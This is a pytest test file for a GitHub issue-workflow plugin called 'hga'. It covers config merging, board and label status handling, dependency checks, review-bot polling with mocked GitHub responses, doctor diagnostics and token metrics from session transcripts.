import json
import re
import shlex
import subprocess
import sys
from datetime import date, datetime, timedelta, timezone
from pathlib import Path

import pytest
from conftest import SCRIPTS, load


def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(data), encoding="utf-8")


def test_defaults_without_any_configuration(hga, tmp_path):
    c = hga.load_config()
    assert c["review"]["provider"] == "local"
    assert c["github"]["project"] is None
    assert c["slack"] is None
    assert c["labels"] == {"in_progress": "in-progress", "in_review": "in-review", "closing": None}
    assert c["live_test"] == {"browser": "builtin"}
    assert c["sources"] == {"team": None, "user": None, "project": None}
    assert c["knowledge_dir"] == str(tmp_path / "kb")


def test_user_overrides_team_overrides_defaults(hga, tmp_path):
    write(tmp_path / "kb" / "hga.config.json", {
        "language": "hu",
        "github": {"project": "Engineering", "fields": {"status": "Stage"}},
        "review": {"provider": "codex"},
    })
    write(tmp_path / "user.json", {"review": {"provider": "copilot"}, "knowledge_dir": "/ignored/by/env"})
    c = hga.load_config()
    assert c["language"] == "hu"
    assert c["github"]["project"] == "Engineering"
    # deep merge keeps the other default fields
    assert c["github"]["fields"] == {"status": "Stage", "iteration": "Iteration", "priority": "Priority", "effort": "Effort"}
    assert c["review"] == {"provider": "copilot", "ask_after_rounds": 5}
    assert c["sources"]["team"].endswith("hga.config.json")


def test_knowledge_dir_from_user_config(hga, tmp_path, monkeypatch):
    monkeypatch.delenv("HGA_KNOWLEDGE_DIR")
    write(tmp_path / "user.json", {"knowledge_dir": str(tmp_path / "elsewhere")})
    write(tmp_path / "elsewhere" / "hga.config.json", {"language": "de"})
    c = hga.load_config()
    assert c["knowledge_dir"] == str(tmp_path / "elsewhere")
    assert c["language"] == "de"


def test_configured_time_zone(hga, tmp_path):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    assert datetime(2026, 1, 1, tzinfo=hga.local_tz()).utcoffset() == timedelta(0)


def test_canonical_status(hga):
    assert hga.canonical_status("In Progress") == "in_progress"
    assert hga.canonical_status("todo") == "todo"
    assert hga.canonical_status("Done") == "done"
    assert hga.canonical_status("In Review") == "in_review"


def test_label_status(hga):
    assert hga.label_status(set()) == "Todo"
    assert hga.label_status({"in-progress"}) == "In Progress"
    assert hga.label_status({"in-progress", "in-review"}) == "In Review"
    assert hga.label_status({"done"}) == "Todo"


def test_is_done_is_the_closed_state(hga):
    assert hga.is_done({"state": "CLOSED", "stateReason": "COMPLETED"})
    assert hga.is_done({"state": "CLOSED", "stateReason": "NOT_PLANNED"})
    # without labels.closing, a label does not close an issue
    assert not hga.is_done({"state": "OPEN", "labels": {"nodes": [{"name": "done"}]}})


def test_closing_label_closes_an_open_issue(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"labels": {"closing": "done"}})
    assert hga.is_done({"state": "OPEN", "labels": {"nodes": [{"name": "done"}]}})
    assert not hga.is_done({"state": "OPEN", "labels": {"nodes": [{"name": "in-review"}]}})
    deps = {"blockedBy": {"nodes": [
        {"number": 1, "title": "a", "state": "OPEN", "labels": {"nodes": [{"name": "done"}]}},
        {"number": 2, "title": "b", "state": "OPEN", "labels": {"nodes": []}},
    ]}, "blocking": {"nodes": []}}
    assert hga.print_deps("acme/web-app", 9, deps) == [2]
    assert "#1 [closed · label done] a" in capsys.readouterr().out
    # a closed prerequisite does not block, and a closed issue is not in any group
    buckets, _ = hga.bucket_issues([
        issue(3, ["ready-for-agent"], blockers=[1], board="Todo") | {"blockedBy": {"nodes": deps["blockedBy"]["nodes"][:1]}},
        issue(4, ["done"], board="Done"),
    ], "Eng")
    assert [r["number"] for r in buckets["ready"]] == [3]
    assert all(r["number"] != 4 for rows in buckets.values() for r in rows)


def test_print_deps_flags_prerequisites_closed_without_completion(hga, capsys):
    deps = {
        "blockedBy": {"nodes": [
            {"number": 1, "title": "a", "state": "CLOSED", "stateReason": "COMPLETED"},
            {"number": 2, "title": "b", "state": "CLOSED", "stateReason": "NOT_PLANNED"},
            {"number": 3, "title": "c", "state": "OPEN", "stateReason": None},
        ]},
        "blocking": {"nodes": []},
    }
    assert hga.print_deps("acme/web-app", 9, deps) == [3]
    out = capsys.readouterr().out
    assert "#1 [closed · COMPLETED] a" in out and "#3 [open] c" in out
    assert "CLOSED WITHOUT COMPLETION: #2" in out
    assert "OPEN PREREQUISITE: #3" in out


def issue(n, labels=(), blockers=(), board=None, assignees=()):
    return {
        "number": n,
        "title": f"t{n}",
        "assignees": {"nodes": [{"login": x} for x in assignees]},
        "labels": {"nodes": [{"name": x} for x in labels]},
        "blockedBy": {"nodes": [{"number": b, "state": "OPEN"} for b in blockers]},
        "projectItems": {"nodes": [] if board is None else [{"project": {"title": "Eng"}, "fieldValueByName": {"name": board}}]},
    }


def test_buckets_from_labels(hga):
    buckets, off = hga.bucket_issues([
        issue(1, ["ready-for-agent"]),
        issue(2, ["ready-for-agent"], blockers=[9]),
        issue(3, ["ready-for-human"]),
        issue(4, ["needs-info"]),
        issue(5, ["in-progress"]),
        issue(6, ["in-review"]),
        issue(7),
    ], None)
    assert [r["number"] for r in buckets["ready"]] == [1]
    assert buckets["blocked"] == [{"number": 2, "title": "t2", "blockers": [9], "assignees": []}]
    assert [r["number"] for r in buckets["needs_human"]] == [3]
    assert [r["number"] for r in buckets["needs_info"]] == [4]
    assert [r["number"] for r in buckets["in_progress"]] == [5]
    assert [r["number"] for r in buckets["in_review"]] == [6]
    assert [r["number"] for r in buckets["untriaged"]] == [7]
    assert off == 0


def test_buckets_from_board(hga):
    buckets, off = hga.bucket_issues([
        issue(1, ["ready-for-agent"], board="Todo"),
        issue(2, board="In Progress"),
        issue(3, board="Done"),
        issue(4),
        issue(5, board="Backlog"),
    ], "Eng")
    assert [r["number"] for r in buckets["ready"]] == [1]
    assert [r["number"] for r in buckets["in_progress"]] == [2]
    assert [r["number"] for r in buckets["in_review"]] == [3]
    assert off == 1


def test_buckets_in_review_and_done_both_wait_for_the_closing(hga, tmp_path):
    # regression: the base dropped an issue on the In Review option from every group
    buckets, _ = hga.bucket_issues([issue(1, board="In Review"), issue(2, board="Done")], "Eng")
    assert [r["number"] for r in buckets["in_review"]] == [1, 2]
    # the migration: both keys on one option
    write(tmp_path / "kb" / "hga.config.json", {"github": {"statuses": {"in_review": "Done"}}})
    hga.CFG = {}
    buckets, _ = hga.bucket_issues([issue(1, board="Done")], "Eng")
    assert [r["number"] for r in buckets["in_review"]] == [1]


class FakeBoard:
    """gh / gql / issue_items for status-set: a board item, or the labels without a board."""

    def __init__(self, hga, monkeypatch, options=("Todo", "In Progress", "In Review", "Done"), labels=()):
        self.status, self.labels, self.calls = None, set(labels), []
        self.options = [{"id": f"o{i}", "name": n} for i, n in enumerate(options)]
        monkeypatch.setattr(hga, "issue_items", self.issue)
        monkeypatch.setattr(hga, "gql", lambda q, **v: {"node": {"field": {"id": "F", "options": self.options}}})
        monkeypatch.setattr(hga, "gh", self.gh)

    def issue(self, repo, num):
        item = {"id": "I", "project": {"id": "P", "title": "Eng"}, "fieldValueByName": {"name": self.status}}
        return {"state": "OPEN", "labels": {"nodes": [{"name": x} for x in self.labels]},
                "projectItems": {"nodes": [item]}}

    def gh(self, *args):
        self.calls.append(args)
        if args[:2] == ("project", "item-edit"):
            self.status = next(o["name"] for o in self.options if o["id"] == args[-1])
        elif args[:2] == ("label", "list"):
            return json.dumps([{"name": "in-progress"}, {"name": "in-review"}])
        elif args[:2] == ("issue", "edit"):
            for flag, name in zip(args, args[1:]):
                if flag == "--add-label":
                    self.labels.add(name)
                elif flag == "--remove-label":
                    self.labels.discard(name)
        return ""


def test_status_set_board_in_review_then_done(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"github": {"project": "Eng"}})
    board = FakeBoard(hga, monkeypatch)
    assert hga.main(["status-set", "acme/web-app", "18", "In Review"]) == 0
    assert board.status == "In Review"
    assert hga.main(["status-set", "acme/web-app", "18", "Done"]) == 0
    assert board.status == "Done"
    assert "Status: Done · issue: OPEN" in capsys.readouterr().out


def test_status_set_board_without_an_in_review_option(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"github": {"project": "Eng"}})
    FakeBoard(hga, monkeypatch, options=("Todo", "In Progress", "Done"))
    assert hga.main(["status-set", "acme/web-app", "18", "In Review"]) == 4
    assert "unknown status: In Review (available: Todo, In Progress, Done)" in capsys.readouterr().err
    # the migration keeps today's behavior
    write(tmp_path / "kb" / "hga.config.json", {"github": {"project": "Eng", "statuses": {"in_review": "Done"}}})
    hga.CFG = {}
    board = FakeBoard(hga, monkeypatch, options=("Todo", "In Progress", "Done"))
    assert hga.main(["status-set", "acme/web-app", "18", "In Review"]) == 0
    assert board.status == "Done"


def test_status_set_labels_in_review_and_done_keep_the_in_review_label(hga, monkeypatch, capsys):
    board = FakeBoard(hga, monkeypatch, labels={"in-progress", "bug"})
    assert hga.main(["status-set", "acme/web-app", "18", "In Review"]) == 0
    assert board.labels == {"in-review", "bug"}
    assert "Status: In Review (labels)" in capsys.readouterr().out
    assert hga.main(["status-set", "acme/web-app", "18", "Done"]) == 0
    assert board.labels == {"in-review", "bug"}


def test_doctor_reports_a_board_without_the_in_review_option(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "user.json", {"knowledge_dir": str(tmp_path / "kb")})
    write(tmp_path / "kb" / "hga.config.json", {"github": {"project": "Eng"}})
    options = [{"id": "a", "name": "Todo"}, {"id": "b", "name": "In progress"}, {"id": "c", "name": "Done"}]
    asked = []

    def gql(q, **v):
        asked.append(v)
        if "owner" in v:
            return {"repositoryOwner": {"projectsV2": {"nodes": [{"id": "P", "number": 1, "title": "Eng"}]}}}
        return {"node": {"field": {"id": "F", "options": options}}}
    monkeypatch.setattr(hga, "gql", gql)
    monkeypatch.setattr(hga.shutil, "which", lambda name: "x" if name == "gh" else None)
    monkeypatch.setattr(hga.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0, "", ""))
    hga.main(["doctor", "--repo", "acme/web-app"])
    out = capsys.readouterr().out
    assert asked[0] == {"owner": "acme"}
    assert 'MISSING] board status options (acme: Eng) · no option for in_review "In Review"' in out
    options.insert(2, {"id": "d", "name": "in review"})
    hga.main(["doctor", "--repo", "acme/web-app"])
    assert "ok] board status options (acme: Eng) · Todo, In progress, in review, Done" in capsys.readouterr().out
    # the checkout's origin is only a guess: another owner's repository is not a failure; a bad --repo is one line
    monkeypatch.setattr(hga, "gql", lambda q, **v: {"repositoryOwner": {"projectsV2": {"nodes": []}}})
    monkeypatch.setattr(hga, "origin_repo", lambda path: "other/repo")
    hga.main(["doctor"])
    assert '--] board status options · not checked — no "Eng" project for other' in capsys.readouterr().out
    hga.main(["doctor", "--repo", "web-app"])
    assert "MISSING] board status options · expected --repo owner/repo, got: web-app" in capsys.readouterr().out


def test_next_lists_assignees(hga, monkeypatch, capsys):
    # the triage's second claim signal: an assigned ready issue shows who has it (older JSON had no field)
    old = issue(2, ["ready-for-agent"])
    del old["assignees"]
    page = {"pageInfo": {"hasNextPage": False, "endCursor": None},
            "nodes": [issue(1, ["ready-for-agent"], assignees=["bob"]), old]}
    monkeypatch.setattr(hga, "gql", lambda q, **v: {"repository": {"issues": page}})
    assert hga.main(["next", "acme/web-app"]) == 0
    out = capsys.readouterr().out
    assert "#1 t1  [assigned: bob]" in out
    assert "#2 t2\n" in out


def test_current_iteration(hga):
    its = [
        {"id": "a", "title": "Sprint 1", "startDate": "2026-10-01", "duration": 14},
        {"id": "b", "title": "Sprint 2", "startDate": "2026-10-15", "duration": 14},
    ]
    assert hga.current_iteration(its, date(2026, 10, 14))["title"] == "Sprint 1"
    assert hga.current_iteration(its, date(2026, 10, 15))["title"] == "Sprint 2"
    assert hga.current_iteration(its, date(2026, 11, 30)) is None


def test_severity(hga):
    assert hga.severity_of("**<sub><sub>![P1 Badge](https://x)</sub></sub>  Fix it**") == "P1"
    assert hga.severity_of("**logic:** off by one") == "logic"
    assert hga.severity_of("Consider renaming this") == "—"
    assert hga.finding_title("**<sub>![P2 Badge](u)</sub> Title here**\nbody") == "Title here"


def test_fmt_tokens(hga):
    assert hga.fmt_tokens(950) == "950"
    assert hga.fmt_tokens(12_400) == "12k"
    assert hga.fmt_tokens(3_250_000) == "3.2M"


def test_count_tokens_deduplicates_and_respects_since(hga, tmp_path):
    t0 = datetime(2026, 10, 13, 8, 0, tzinfo=timezone.utc)
    rows = [
        {"type": "assistant", "timestamp": t0.isoformat(), "message": {"id": "m1", "model": "x", "usage": {"output_tokens": 10, "input_tokens": 5}}},
        {"type": "assistant", "timestamp": t0.isoformat(), "message": {"id": "m1", "model": "x", "usage": {"output_tokens": 10, "input_tokens": 5}}},
        {"type": "assistant", "timestamp": (t0 + timedelta(hours=1)).isoformat(), "message": {"id": "m2", "model": "x", "usage": {"output_tokens": 7}}},
        {"type": "user", "timestamp": t0.isoformat(), "message": {"content": "hi"}},
    ]
    f = tmp_path / "s.jsonl"
    f.write_text("\n".join(json.dumps(r) for r in rows) + "\nnot json\n", encoding="utf-8")
    all_ = hga.count_tokens([f], None)["x"]
    assert all_["calls"] == 2 and all_["output_tokens"] == 17
    later = hga.count_tokens([f], t0 + timedelta(minutes=30))["x"]
    assert later["calls"] == 1 and later["output_tokens"] == 7


def test_breakdown_review_wait_and_pause(hga):
    t0 = datetime(2026, 10, 13, 8, 0, tzinfo=timezone.utc)
    m = lambda k: t0 + timedelta(minutes=k)  # noqa: E731
    entries = [
        (m(0), {"type": "user", "message": {"content": "go"}, "origin": {"kind": "human"}}),
        (m(1), {"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": "w1", "name": "Bash", "input": {"command": "python3 hga_issue.py review-wait a/b 1"}}]}}),
        (m(21), {"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "w1"}]}}),
        (m(22), {"type": "assistant", "message": {"content": [{"type": "text", "text": "fixing"}]}}),
        (m(52), {"type": "user", "message": {"content": "back"}, "origin": {"kind": "human"}}),
    ]
    b = hga.breakdown(entries, m(0), m(60), 15)
    assert round(b["review_idle"] / 60) == 20
    assert b["review_runs"] == 1
    assert round(b["pause"] / 60) == 30
    assert b["pauses"][0][3] == "ended by a user message"
    assert round(b["active"] / 60) == 10


def test_breakdown_counts_the_gap_before_the_first_message(hga):
    t0 = datetime(2026, 10, 13, 8, 0, tzinfo=timezone.utc)
    m = lambda k: t0 + timedelta(minutes=k)  # noqa: E731
    entries = [(m(30), {"type": "user", "message": {"content": "back"}, "origin": {"kind": "human"}})]
    b = hga.breakdown(entries, m(0), m(40), 15)
    assert round(b["pause"] / 60) == 30 and round(b["active"] / 60) == 10
    assert b["pauses"][0][3] == "ended by a user message"
    # a window without any message is one pause
    assert round(hga.breakdown([], m(0), m(40), 15)["active"]) == 0


def test_scopes(hga):
    text = "  - Token scopes: 'gist', 'project', 'read:org', 'repo'"
    assert hga._scopes(text) == {"gist", "project", "read:org", "repo"}


def test_meta_on_a_user_owned_repository_is_na_and_setting_is_a_no_op(hga, monkeypatch, capsys):
    def gql(q, **v):
        assert "repository(" in q, "no organization lookup, no mutation"
        issue = {"id": "I", "title": "t", "issueType": None, "issueFieldValues": {"nodes": []},
                 "projectItems": {"nodes": []}}
        return {"repository": {"owner": {"__typename": owner}, "issue": issue}}

    monkeypatch.setattr(hga, "gql", gql)
    owner = "User"
    assert hga.main(["meta", "alice/app", "1"]) == 0
    assert capsys.readouterr().out.strip() == "alice/app#1 · Type: n/a · Priority: n/a · Effort: n/a · Iteration: n/a"
    assert hga.main(["meta", "alice/app", "1", "--type", "Bug", "--priority", "Low"]) == 0
    out, err = capsys.readouterr()
    assert "Type: n/a · Priority: n/a · Effort: n/a" in out
    assert "alice is not an organization" in err and "--type, --priority not set" in err
    # an organization without values: empty, to be filled
    owner = "Organization"
    assert hga.main(["meta", "acme/app", "1"]) == 0
    assert "Type: — · Priority: — · Effort: —" in capsys.readouterr().out


def test_meta_without_issue_fields_setting_priority_is_a_no_op(hga, monkeypatch, capsys):
    def gql(q, **v):
        if "issueFieldValues" in q:
            raise RuntimeError("Field 'issueFieldValues' doesn't exist")
        assert "repository(" in q, "no organization lookup, no mutation"
        issue = {"id": "I", "title": "t", "issueType": {"name": "Bug"}, "projectItems": {"nodes": []}}
        return {"repository": {"owner": {"__typename": "Organization"}, "issue": issue}}

    monkeypatch.setattr(hga, "gql", gql)
    assert hga.main(["meta", "acme/app", "1", "--priority", "Low"]) == 0
    out, err = capsys.readouterr()
    assert "Type: Bug · Priority: n/a · Effort: n/a" in out
    assert "issue fields are not available for acme" in err and "--priority not set" in err


def test_cli_config_and_now(hga, capsys):
    assert hga.main(["config"]) == 0
    assert json.loads(capsys.readouterr().out)["review"]["provider"] == "local"
    assert hga.main(["now"]) == 0
    assert datetime.fromisoformat(capsys.readouterr().out.strip()).tzinfo is not None


def test_review_commands_refuse_local_provider(hga, capsys):
    assert hga.main(["review-wait", "a/b", "1"]) == 4
    assert "local" in capsys.readouterr().out


HEAD = "abc1234" + "0" * 33
COPILOT = {"login": "copilot-pull-request-reviewer[bot]", "type": "Bot"}


def fake_review_api(hga, monkeypatch, reviews, inline=()):
    """review-wait against canned GitHub answers (Copilot)."""
    def gh(*args):
        if args[:2] == ("pr", "view"):
            return json.dumps({"headRefOid": HEAD})
        path = args[1]
        if path.endswith("/reviews"):
            return json.dumps(reviews)
        if path.startswith("repos/a/b/pulls/") and path.endswith("/comments"):
            return json.dumps(list(inline))
        return "[]"
    monkeypatch.setattr(hga, "gh", gh)
    monkeypatch.setattr(hga.time, "sleep", lambda s: None)


def review(state, commit=HEAD, user=COPILOT, rid=7, body=""):
    return {"id": rid, "state": state, "commit_id": commit, "user": user, "body": body, "html_url": "u"}


def wait(hga, timeout="0.001"):
    return hga.main(["review-wait", "a/b", "1", "--provider", "copilot", "--timeout-min", timeout, "--interval", "0"])


def test_review_wait_clean_comment_review(hga, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("COMMENTED")])
    assert wait(hga, "1") == 0
    assert "no significant findings" in capsys.readouterr().out


def test_review_wait_changes_requested_without_inline_is_a_finding(hga, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("CHANGES_REQUESTED", body="Missing null check in export.")])
    assert wait(hga, "1") == 1
    out = capsys.readouterr().out
    assert "changes requested" in out and "Missing null check" in out and "👍" not in out


def test_review_wait_ignores_dismissed_and_other_commits(hga, monkeypatch, capsys):
    other = "abc1234" + "f" * 33  # same 7-character prefix, another commit
    fake_review_api(hga, monkeypatch, [review("DISMISSED"), review("COMMENTED", commit=other, rid=8)])
    assert wait(hga) == 2
    assert "timeout" in capsys.readouterr().out


def test_review_wait_ignores_people_named_like_the_bot(hga, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("COMMENTED", user={"login": "someone-copilot-unrelated", "type": "User"})])
    assert wait(hga) == 2


def test_review_wait_lists_inline_findings(hga, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("COMMENTED")],
                    inline=[{"id": 3, "pull_request_review_id": 7, "path": "x.py", "line": 4, "body": "**high** Bug"}])
    assert wait(hga, "1") == 1
    assert "1 inline finding(s)" in capsys.readouterr().out


def test_review_wait_short_sha_records_the_full_head_and_step_8_passes(hga, tmp_path, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("COMMENTED")])
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    hga.cfg()["review"]["provider"] = "copilot"
    monkeypatch.setattr(hga, "pr_files_labels", lambda repo, pr: ({"plugins/hga/x.py": 100000}, set()))
    monkeypatch.setattr(hga, "issue_labels", lambda repo, num: set())
    monkeypatch.setattr(hga, "ci_facts", lambda repo, head: [hga.fact("ci", True, "ok")])
    code = hga.main(["review-wait", "a/b", "1", "--provider", "copilot", "--sha", HEAD[:7], "--issue", "5",
                     "--timeout-min", "1", "--interval", "0"])
    assert code == 0
    assert [(r["provider"], r["head"], r["result"]) for r in hga.load_evidence("a/b", 5)["reviews"]] == [
        ("copilot", HEAD, "clean")]
    capsys.readouterr()
    done_on(hga, HEAD, repo="a/b", num=5, pr_num=1)
    assert hga.main(["evidence", "a/b", "5", "--step", "8", "--pr", "1"]) == 0
    assert "ok     bot_review_clean" in capsys.readouterr().out


def test_review_wait_refuses_a_sha_that_is_not_the_head(hga, tmp_path, monkeypatch, capsys):
    fake_review_api(hga, monkeypatch, [review("COMMENTED")])
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    code = hga.main(["review-wait", "a/b", "1", "--provider", "copilot", "--sha", "abc1234f", "--issue", "5",
                     "--timeout-min", "1", "--interval", "0"])
    assert code == 6
    assert "is not the PR's head" in capsys.readouterr().out
    assert hga.load_evidence("a/b", 5)["reviews"] == []


def test_review_wait_does_not_take_another_commit_sharing_the_prefix(hga, tmp_path, monkeypatch, capsys):
    other = "abc1234" + "f" * 33  # a clean review of another commit with the same 7-character prefix as the head
    fake_review_api(hga, monkeypatch, [review("COMMENTED", commit=other)])
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    code = hga.main(["review-wait", "a/b", "1", "--provider", "copilot", "--sha", "abc1234", "--issue", "5",
                     "--timeout-min", "0.001", "--interval", "0"])
    assert code == 2 and "timeout" in capsys.readouterr().out
    assert hga.load_evidence("a/b", 5)["reviews"] == []


def test_triage_labels_dropped_only_when_work_starts(hga):
    labels = {"bug", "ready-for-agent", "in-progress"}
    assert hga.triage_labels_to_drop("in_progress", labels) == ["ready-for-agent"]
    assert hga.triage_labels_to_drop("done", labels) == []
    assert hga.triage_labels_to_drop("todo", labels) == []


def test_doctor_before_init_is_not_a_failure(hga, capsys):
    # no user configuration and no knowledge base yet: /hga:init is the fix, not an error
    hga.main(["doctor"])
    out = capsys.readouterr().out
    assert "not set up yet — run /hga:init" in out
    assert "MISSING] knowledge base" not in out


def test_doctor_after_init_requires_the_knowledge_base(hga, tmp_path, capsys):
    write(tmp_path / "user.json", {"knowledge_dir": str(tmp_path / "kb")})
    hga.main(["doctor"])
    assert "MISSING] knowledge base" in capsys.readouterr().out


def test_doctor_reports_a_configuration_newer_than_the_plugin(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"schema": hga.CONFIG_SCHEMA + 1, "language": "en"})
    write(tmp_path / "user.json", {"schema": "1"})
    assert hga.main(["doctor"]) == 1
    out = capsys.readouterr().out
    assert f"MISSING] team configuration schema · {tmp_path / 'kb' / 'hga.config.json'} has schema 2" in out
    assert "update the plugin: claude plugin update hga@hga-plugins" in out
    assert 'MISSING] user configuration schema · schema must be a positive whole number, not "1"' in out


@pytest.mark.parametrize("schema", [{}, {"schema": 1}])
def test_configuration_without_or_with_schema_1_is_clean(hga, tmp_path, capsys, schema):
    # every file written before the field existed is schema 1: it loads as before, doctor adds no problem
    write(tmp_path / "kb" / "hga.config.json", {**schema, "language": "en"})
    write(tmp_path / "user.json", {**schema, "knowledge_dir": str(tmp_path / "kb")})
    assert hga.config_problems(hga.load_config()) == []
    hga.main(["doctor"])
    assert "schema" not in capsys.readouterr().out


def test_init_templates_write_the_configuration_schema(hga):
    init = SCRIPTS / "init"
    assert json.loads((init / "templates" / "hga.config.json").read_text(encoding="utf-8"))["schema"] == hga.CONFIG_SCHEMA
    skill = (init / "SKILL.md").read_text(encoding="utf-8")
    assert '`{"schema": 1, "knowledge_dir": "<dir>"}`' in skill  # the user configuration
    assert '`{"schema": 1, "language": …, "timezone": …}`' in skill  # quick's team file


def test_issue_skill_has_no_path_without_the_step_tool():
    # #88: without mcp__hga__step there is no evidence gate, no closure rule and no metrics record
    skill = (SCRIPTS / "issue" / "SKILL.md").read_text(encoding="utf-8")
    assert "Without the tool, skip the pane" not in skill
    assert "only with `mcp__hga__step`" not in skill
    assert "**Without `mcp__hga__step`, stop at step 0, before the claim.**" in skill


def test_issue_skill_references_resolve():
    # #29: every reference the core points to exists, and every reference file has a pointer
    issue = SCRIPTS / "issue"
    core = (issue / "SKILL.md").read_text(encoding="utf-8")
    named = set(re.findall(r"\$\{CLAUDE_SKILL_DIR\}/references/([\w-]+\.md)", core))
    assert named, "the core reads no reference file"
    assert named == {f.name for f in (issue / "references").glob("*.md")}


def test_config_problems_defaults_are_clean(hga):
    assert hga.config_problems(hga.load_config()) == []


def test_config_problems_catch_bad_fields(hga, tmp_path):
    write(tmp_path / "kb" / "hga.config.json", {
        "timezone": "",
        "github": {"fields": {"status": ""}, "statuses": {"done": None}},
        "labels": {"in_review": " "},
        "review": {"provider": "codex", "ask_after_rounds": 0},
        "parallel": {"max_per_repo": True},
        "live_test": {"browser": "firefox"},
    })
    text = "\n".join(hga.config_problems(hga.load_config()))
    assert "timezone must be" in text
    assert "github.fields.status" in text
    assert "github.statuses.done" in text and "github.statuses.todo" not in text
    assert "labels.in_review" in text and "labels.in_progress" not in text
    assert "review.ask_after_rounds" in text
    assert "parallel.max_per_repo" in text  # a boolean is not a number
    assert "review.provider" not in text
    assert "live_test.browser" in text and "labels.closing" not in text


def test_config_problems_report_sections_that_are_not_objects(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {
        "review": "local",
        "github": {"fields": "Status", "statuses": ["Todo"]},
        "labels": None,
        "slack": "#dev",
        "risk": [],
    })
    problems = hga.config_problems(hga.load_config())
    text = "\n".join(problems)
    assert 'review must be an object with the fields provider, ask_after_rounds, not "local"' in text
    assert "review.provider" not in text and "review.ask_after_rounds" not in text
    assert "github.fields must be an object" in text and "github.fields.status" not in text
    assert "github.statuses must be an object" in text and "github.statuses.todo" not in text
    assert "risk must be an object" in text and "risk.low_paths" not in text
    assert "labels.in_progress" in text  # null: its fields one by one
    assert "slack must be null" in text
    assert hga.main(["doctor"]) == 1
    out = capsys.readouterr().out
    assert "review provider · None" in out and "review must be an object" in out


def test_cli_config_warns_on_problems_but_prints(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"review": {"ask_after_rounds": "5"}})
    assert hga.main(["config"]) == 0
    captured = capsys.readouterr()
    assert json.loads(captured.out)["review"]["ask_after_rounds"] == "5"
    assert "warning: configuration: review.ask_after_rounds" in captured.err


# --- metrics record ----------------------------------------------------------------------------

T0 = datetime(2026, 10, 13, 8, 0, tzinfo=timezone.utc)


def at(minutes):
    return T0 + timedelta(minutes=minutes)


def ms(minutes):
    return int(at(minutes).timestamp() * 1000)


def reply(minutes, mid, model, out, **extra):
    return {"type": "assistant", "timestamp": at(minutes).isoformat(),
            "message": {"id": mid, "model": model, "usage": {"output_tokens": out, "input_tokens": 1}, **extra}}


def transcripts(tmp_path, hga, monkeypatch, sid="sess-1"):
    """A session with a subagent: replies in every section, one before the start, one after the end, and a
    20-minute review-wait during the review."""
    projects = tmp_path / "projects"
    monkeypatch.setattr(hga, "PROJECTS_DIR", projects)
    main = [
        {"type": "user", "timestamp": at(0).isoformat(), "message": {"content": "take #18"}, "origin": {"kind": "human"}},
        reply(-60, "m0", "claude-opus-5-5", 1000),
        reply(1, "m1", "claude-opus-5-5", 10),
        reply(20, "m2", "claude-opus-5-5", 100),
        reply(51, "m3", "claude-opus-5-5", 5, content=[
            {"type": "tool_use", "id": "w1", "name": "Bash", "input": {"command": "hga_issue.py review-wait acme/web-app 31"}}]),
        {"type": "user", "timestamp": at(71).isoformat(), "message": {"content": [{"type": "tool_result", "tool_use_id": "w1"}]}},
        reply(90, "m4", "claude-opus-5-5", 7),
        reply(120, "m5", "claude-opus-5-5", 3000),
    ]
    sub = [reply(60, "s1", "claude-sonnet-5-5", 50), reply(60, "s1", "claude-sonnet-5-5", 50)]
    p = projects / "-work-web-app" / f"{sid}.jsonl"
    p.parent.mkdir(parents=True)
    p.write_text("\n".join(json.dumps(r) for r in main) + "\n", encoding="utf-8")
    s = projects / "-work-web-app" / sid / "subagents" / "agent-a.jsonl"
    s.parent.mkdir(parents=True)
    s.write_text("\n".join(json.dumps(r) for r in sub) + "\n", encoding="utf-8")


def step(state, start=None, end=None, evidence=""):
    out = {"state": state, "evidence": evidence}
    if start is not None:
        out["startedAt"] = ms(start)
    if end is not None:
        out["endedAt"] = ms(end)
    return out


def state_file(tmp_path, hga, monkeypatch, start=0, **over):
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    steps = [None] * 13
    steps[0] = step("done", 0, 5)
    steps[5] = step("done", 10, 40)
    steps[6] = step("skipped", None, 40, "no browser")  # skipped without an in_progress: no start
    steps[7] = step("done", 45, 50)
    steps[8] = step("done", 50, 80)
    steps[9] = step("done", 85, 86)
    steps[12] = step("done", 100, 105)
    data = {
        "issue": "acme/web-app#18", "verb": "fix", "startedAt": ms(start), "steps": steps,
        "updatedAt": ms(105), "session": "sess-1",
        "fiveHour": {"start": {"at": ms(0), "percentUsed": 21.5}, "end": {"at": ms(105), "percentUsed": 48.25}},
        **over,
    }
    write(tmp_path / "issue" / "acme-web-app-18.json", data)
    return data


def record(hga, capsys, *args):
    assert hga.main(["metrics-record", "acme/web-app", "18", *args]) == 0
    path = capsys.readouterr().out.strip()
    return path, json.loads(open(path, encoding="utf-8").read())


def test_tokens_until_is_exclusive(hga, tmp_path, monkeypatch):
    transcripts(tmp_path, hga, monkeypatch)
    files = sorted((tmp_path / "projects").rglob("*.jsonl"))
    window = hga.count_tokens(files, at(0), at(60))
    assert window["claude-opus-5-5"]["output_tokens"] == 10 + 100 + 5
    assert "claude-sonnet-5-5" not in window  # the subagent's reply is at 60: not before the end
    assert hga.count_tokens(files, None, at(0))["claude-opus-5-5"]["output_tokens"] == 1000


def test_cli_tokens_since_until(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    transcripts(tmp_path, hga, monkeypatch)
